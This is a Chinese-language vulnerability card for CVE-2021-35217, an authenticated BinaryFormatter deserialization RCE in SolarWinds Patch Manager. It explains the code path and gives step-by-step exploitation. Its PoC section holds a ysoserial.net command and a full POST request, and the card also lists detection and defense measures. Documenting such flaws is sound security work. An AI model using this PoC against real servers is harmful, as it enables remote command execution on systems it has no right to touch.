---
id: web-dotnet-deser-solarwinds-pm-wsasyncexecutetasks-binaryformatter
title: CVE-2021-35217 SolarWinds Patch Manager WSAsyncExecuteTasks.aspx 认证后 BinaryFormatter 反序列化 RCE
type: scenario
domain: web
path: web/dotnet/deserialization
technique: solarwinds-pm-wsasyncexecutetasks-servercontroldefinition-binaryformatter
tags:
- web
- dotnet
- deserialization
- binaryformatter
- solarwinds
- rce
- authenticated
cve:
- CVE-2021-35217
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V871
  verified_at: '2026-11-16T19:45:32+08:00'
  notes: 已对照原文全文与7张图核对：01.png官方CVE表=WSAsyncExecuteTasks Deserialization Untrusted Data RCE(CVE-2021-35217, ZDI/Jangggggg)；02.png OnInit JavaScriptSerializer.Deserialize<JSTaskItem[]>后ExecuteItem；03.png UrlDecode+按|/=/config.*拆字典+LoadControl+is ScmResourceBaseAsync门槛；04.png GroupsMissingUpdateCtrl.ascx为ScmResourceBaseAsync子类；05.png OnLoad按;拆PreLoadMethodSerial、Activator.CreateInstance/GetMethod/Invoke并先求值Deserialize<object>(ParametersSerial)；06.png Base64Helper.Base64Decode+BinaryFormatter.Deserialize；07.png w3wp.exe派生cmd/conhost/PING——均与卡一致。重要更正：原文截图旧通告措辞'A person without any privileges'易误读，但SolarWinds现行官方通告与NVD(psirt)均写'An Authenticated Attacker'/Authentication required，ZDI-21-1247明确'Authentication is required to exploit'、NETWORK SERVICE上下文、CVSS 3.1 8.8 PR:L；原文PoC请求亦携带.ASPXAUTH/XSRF-TOKEN会话Cookie。已将标题/标签/正文/触发条件中的'未授权/无需认证'更正为'低权限认证后'，severity critical→high，并修正'nt authority\system'测试环境为ZDI所述NETWORK SERVICE上下文。dedup：与chart.ashx XmlSerializer(同产品异sink)、Orion RenderControl(异CVE)、U9(异产品)非同一链，dedup_review成立；dup-scan无本卡pair；关联wiki目标均存在；跳过CVE-2021-35215合理(仅前言引用)。未验证点：未搭建SolarWinds复现；按brief原文无版本区间故未set-versions(官方公告称2020.2.5及更早受影响/2020.2.6
    HF1修复，仅记录于notes)。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-solarwinds-pm-wsasyncexecutetasks-binaryformatter/
draft: false
kb_aliases:
- CVE-2021-35217
- SolarWinds Patch Manager RCE
- WSAsyncExecuteTasks
- ServerControlDefinition 反序列化
- ScmResourceBaseAsync PreLoadMethodSerial
---

## 一句话结论

SolarWinds Patch Manager 的 `/Orion/PM/Controls/WSAsyncExecuteTasks.aspx` 需一个低权限已认证账户（官方通告与 ZDI 均写明需认证；原文 PoC 请求携带有效 `.ASPXAUTH`/`XSRF-TOKEN` 会话 Cookie）：请求体 JSON 的 `ServerControlDefinition` 被按 `|`、`=` 拆成字典，`Control` 键可加载任意 `.ascx` 控件并用 `config.*` 键设置其属性；选一个 `ScmResourceBaseAsync` 子类控件并设置 `config.PreLoadMethodSerial` 后，其 `OnLoad` 会用 `BinaryFormatter` 反序列化 `config.ParametersSerial`，直接造成以 IIS 工作进程权限执行命令的 RCE。

## 原理

- **入口**：`WSAsyncExecuteTasks.aspx` 的 `OnInit` 用 `JavaScriptSerializer` 把请求体反序列化为 `JSTaskItem` 列表，外层 JSON 本身不执行代码；随后对每项调用 `ExecuteItem(item)`。
- **可控属性注入**：`ExecuteItem` 把 `item.ServerControlDefinition` 先 `UrlDecode`，再按 `|` 切段、按 `=` 切键值，放入 `Dictionary<String,String>`；键 `Control` 的值交给 `LoadControl()` 加载控件，其余以 `config.` 开头的键经 `PropertySetter.SetProperty(obj, key.Replace("config.",""), value)` 写入控件属性。因此攻击者可任意设置该控件的序列化相关属性。
- **类型门槛**：只有 `obj is ScmResourceBaseAsync` 才继续，否则直接返回；程序目录下存在多个该基类子控件（如 `~/Orion/PM/Controls/Update/GroupsMissingUpdateCtrl.ascx`），选择一个即可满足判断。
- **危险 sink**：`ScmResourceBaseAsync.OnLoad` 判断 `PreLoadMethodSerial` 非空后，按 `;` 拆出类型名与方法名，`Activator.CreateInstance` 创建类型、`GetMethod(name)` 取方法，并以 `new object[]{ Serializer.Deserialize<object>(this.ParametersSerial) }` 作为参数调用；该 `Deserialize<T>` 先 Base64 解码再用 `BinaryFormatter.Deserialize`。C# 实参在调用前求值，因此即使方法名不存在（原文用 `asd`），`BinaryFormatter` 反序列化也已执行——攻击者只需控制 `ParametersSerial`。
- **认证要求**：SolarWinds 官方通告与 ZDI 均描述为 “An Authenticated Attacker” / “Authentication is required”，CVSS PR:L（低权限）；原文 PoC 请求也携带有效 `.ASPXAUTH`、`XSRF-TOKEN` 会话 Cookie，并非未授权入口（原文截图旧版通告措辞易误读）。
- **为什么能 RCE**：`BinaryFormatter` 反序列化不可信数据会执行 gadget 链；ysoserial.net 的 `SessionSecurityToken` 等 gadget 可在反序列化时执行任意命令，进程为 IIS 的 `w3wp.exe` 服务账户（ZDI 描述为 `NETWORK SERVICE` 上下文；原文进程树可确认命令由 w3wp.exe 派生）。

## 触发条件

- 目标运行含漏洞的 SolarWinds Patch Manager，Web 端口（本例 8787）上的 `/Orion/PM/Controls/WSAsyncExecuteTasks.aspx` 可访问。
- 攻击者能向该端点 POST JSON；需持有低权限有效账户与会话（认证后利用，非未授权）。
- 目标 .NET 运行时仍允许 `BinaryFormatter`（该类产品默认环境满足），且所需 gadget 类型可用。

## 利用步骤

1. 访问 `http://<target>:8787/Orion/PM/Controls/WSAsyncExecuteTasks.aspx` 确认端点存在。
2. 用 ysoserial.net 生成 BinaryFormatter 载荷：`ysoserial.exe -f binaryformatter -g SessionSecurityToken -c "<command>"`。
3. 由于 `ServerControlDefinition` 对值做 `UrlDecode` 且整体放在 JSON 中，先把载荷做 `HttpServerUtility.UrlTokenEncode` 编码。
4. 构造 JSON 数组 POST：`ServerControlDefinition` 为 `Control=~/Orion/PM/Controls/Update/GroupsMissingUpdateCtrl.ascx|config.ParametersSerial=<编码载荷>|config.PreLoadMethodSerial=<任意类型>;<任意方法>`，`Parameters` 为空数组。
5. 命令在服务器 `w3wp.exe` 上下文中执行；可通过回连或时间盲测验证。

## PoC

```text
ysoserial.exe -f binaryformatter -g SessionSecurityToken -c "ping <attacker>" > payload.b64
# 对 payload 做 UrlTokenEncode 后填入下方 <PAYLOAD>

POST /Orion/PM/Controls/WSAsyncExecuteTasks.aspx HTTP/1.1
Host: <target>:8787
Content-Type: application/json

[{"ResourceId":null,"Hash":null,"ServerMethod":null,"ServerControlDefinition":"Control=~/Orion/PM/Controls/Update/GroupsMissingUpdateCtrl.ascx|config.ParametersSerial=<PAYLOAD>|config.PreLoadMethodSerial=SolarWinds.Orion.Core.Models.Actions.Contexts.AlertingActionContext, SolarWinds.Orion.Actions.Models;asd","Parameters":[]}]
```

## 变体与关联

- 关联：[[web-dotnet-deser-solarwinds-pm-chart-ashx-xmlserializer-rce]]（同产品另一端点 XmlSerializer sink）、[[web-dotnet-deser-solarwinds-orion-actionpluginbaseview-typenamehandling]]（CVE-2021-35215 同类 Orion 反序列化）、[[web-dotnet-deser-solarwinds-arm-iformtemplate-typenamehandling]]。
- 变体：换用其他 `ScmResourceBaseAsync` 子控件（`Summary.*`、`Update.*` 等多处）；换其他 BinaryFormatter gadget（如 ObjectDataProvider、TextFormattingRunProperties）。
- 检测线索：请求体出现 `ServerControlDefinition` 与 Base64 魔数 `AAEAAAD/////`（BinaryFormatter 序列化头）。

## 检测与防御

- 检测：WAF/流量审计匹配 `WSAsyncExecuteTasks.aspx` 异常 POST、`ServerControlDefinition` 中的 `config.PreLoadMethodSerial` 与 Base64 `AAEAAAD/////`；进程审计关注 `w3wp.exe` 派生 cmd/powershell；EDA 关注 `BinaryFormatter` 反序列化行为。
- 防御：升级到修复版本；限制该端点访问（管理网段/认证）；在 .NET 中禁用 `BinaryFormatter` 或设置 `SerializationBinder` 白名单；删除/限制可利用 gadget 类型；最小化 IIS 应用池权限。
